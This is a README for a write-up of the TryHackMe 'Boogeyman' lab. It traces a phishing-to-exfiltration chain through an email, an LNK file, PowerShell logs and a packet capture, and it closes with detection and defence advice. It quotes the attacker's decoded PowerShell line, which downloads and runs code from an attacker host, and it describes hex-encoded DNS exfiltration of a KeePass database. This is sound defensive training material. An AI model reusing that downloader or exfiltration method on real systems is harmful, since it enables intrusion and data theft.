# 🕵️ Boogeyman - TryHackMe Incident Investigation

A phishing email reached a finance employee at Quick Logistics LLC, delivered a shortcut instead of an invoice, and ended with her password database leaving the workstation one DNS query at a time.

This repository works through the room from the artefacts it provides: the raw message, the PowerShell operational log and the packet capture. Each stage is written from the screenshots of that work.

---

## 📌 Stages Covered

### 📧 Email Analysis

The message, its authentication results, the attachment and what the recipient was asked to do.

➡️ [View Email Analysis](./Email-Analysis/analysis.md)

**Tools:** Thunderbird, `cat`, unzip

---

### 🔗 LNK and Payload

The archive password, the shortcut inside it, its metadata, and the one line downloader it runs.

➡️ [View LNK and Payload Analysis](./LNK-and-Payload/analysis.md)

**Tools:** LNKParse3

---

### ⚡ PowerShell Logs

Event 4104 script blocks: reconnaissance, Seatbelt, the Sticky Notes database, the KeePass read and the DNS loop.

➡️ [View PowerShell Log Analysis](./PowerShell-Logs/analysis.md)

**Tools:** `evtx2json`, `jq`

---

### 🌐 Network Traffic and Exfiltration

Payload delivery from a Python SimpleHTTP server, the C2 beacon, decoded command output, and the DNS channel that carried the database out.

➡️ [View Network Traffic Analysis](./Network-Traffic-and-Exfiltration/analysis.md)

**Tools:** Wireshark, tshark, CyberChef, Python, KeePassXC

---

## 🧩 The Attack Chain

1. `agriffin@bpakcaging.xyz` mails `julianne.westcott@hotmail.com` about an overdue invoice with `Invoice.zip` attached. SPF and DKIM pass for the sender's own domain and DMARC is not enforced.
2. The archive is password protected and the password is in the message body. Inside is one file: `Invoice_20230103.lnk`.
3. The shortcut runs `powershell.exe -nop -windowstyle hidden -enc <base64>`, which downloads and runs `http://files.bpakcaging.xyz/update/`.
4. That host is Python's SimpleHTTP server. It returns a 522-byte stager that beacons to `cdn.bpakcaging.xyz:8080`: poll for a command, run it, POST the output, sleep 0.8 seconds, repeat.
5. Seatbelt is downloaded and run four ways for host enumeration. `sq3.exe` is fetched and used to read the Sticky Notes database `plum.sqlite`, which holds a note labelled Master Password.
6. `C:\Users\j.westcott\Documents\protected_data.kdbx` is read and sent out as hex labels in DNS queries. 89 queries reassemble to 2206 bytes, the KeePass database, which opens in KeePassXC with a Homebanking entry named `Company Card`.

---

## 📋 Room Questions Answered

| Question | Answer | Stage |
| --- | --- | --- |
| Sender address | `agriffin@bpakcaging.xyz` | Email Analysis |
| Victim address | `julianne.westcott@hotmail.com` | Email Analysis |
| Third-party mail relay from the DKIM-Signature and List-Unsubscribe headers | Not recorded in the evidence. Those two headers are not in any screenshot; `Authentication-Results` shows `header.d=bpakcaging.xyz`, so the verified signature is the sender's own | Email Analysis |
| File name inside the encrypted attachment | `Invoice_20230103.lnk` | Email Analysis |
| Attachment password | `Invoice2023!` | Email Analysis |
| Encoded payload in the LNK Command Line Arguments | `-nop -windowstyle hidden -enc aQBlAHgAIAAo...`, decoding to `iex (new-object net.webclient).downloadString(('http://files.bpakcaging.xyz/update/'))` | LNK and Payload |
| The two attacker domains | `files.bpakcaging.xyz` for payload hosting, `cdn.bpakcaging.xyz` for command and control | Network Traffic |
| Enumeration tool downloaded | Seatbelt, saved as `sb.exe`, run four ways | PowerShell Logs |
| File accessed with `sq3.exe`, full path with escaped backslashes | `C:\\Users\\j.westcott\\AppData\\Local\\Packages\\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\\LocalState\\plum.sqlite` | PowerShell Logs |
| Software that uses that file | Microsoft Sticky Notes | PowerShell Logs |
| Exfiltrated file name | `protected_data.kdbx` | PowerShell Logs |
| File type behind the `.kdbx` extension | KeePass database (KDBX). The recovered file starts `03d9 a29a 67fb 4bb5` and opens in KeePassXC | Network Traffic |
| Encoding used for exfiltration | hex, one chunk per DNS query name | PowerShell Logs |
| Exfiltration tool | `nslookup`, driven in a PowerShell loop | PowerShell Logs |
| Software hosting the payload server | Python SimpleHTTP, `SimpleHTTP/0.6 Python/3.10.7` | Network Traffic |
| HTTP method the C2 uses for command output | POST to `/27fe2489` | Network Traffic |
| Exfiltration protocol | DNS | Network Traffic |
| Exfiltrated file's password | The Sticky Notes note labelled `Master Password`, decoded from the 1522-byte POST body | Network Traffic |
| Card number inside the file | The Homebanking entry `Company Card`, holding the account number, CVV and expiry date for Quick Logistics LLC | Network Traffic |

---

## 🔎 Detection Perspective

* Script block logging (Event 4104) is what made this intrusion readable. Without it the log shows process starts, not commands.
* A host reading `plum.sqlite` or any browser or notes SQLite database is a strong signal: legitimate administration rarely touches those files.
* PowerShell making a POST every second to the same URI with a fixed custom header is a beacon, not browsing.
* DNS queries whose labels are long hex strings under one domain are the classic exfiltration pattern, and `dns.flags.response == 0` with a name-length filter finds them quickly.
* `Invoke-WebRequest` from a hidden PowerShell process is worth alerting on by itself, and the default PowerShell user agent makes that traffic easy to isolate.
* Data leaving as decimal character codes will not match content rules that look for readable strings.

---

## 🛡️ Defensive Measures

* Enable PowerShell script block logging and forward the events off the host.
* Block or alert on `powershell.exe -windowstyle hidden -enc` launched from an Office or archive context.
* Restrict outbound traffic to port 8080 and to newly registered domains.
* Monitor DNS for high-entropy labels and for volume to a single domain.
* Keep password managers and their master passwords out of notes, browser autofill and plain files.
* Treat password protected archives from unknown senders as suspicious even when the password arrives in the same email.

---

## 🖥️ Lab Environment

* **Platform:** TryHackMe
* **Artefacts:** `dump.eml`, `powershell.evtx`, `capture.pcapng`
* **Analysis Tools:** Thunderbird, LNKParse3, `evtx2json`, `jq`, Wireshark, tshark, CyberChef, Python, KeePassXC
* **Focus:** Phishing to exfiltration, host and network forensics

---

## ⚠️ Disclaimer

This project was conducted in a controlled cybersecurity learning environment for educational and defensive security analysis purposes.
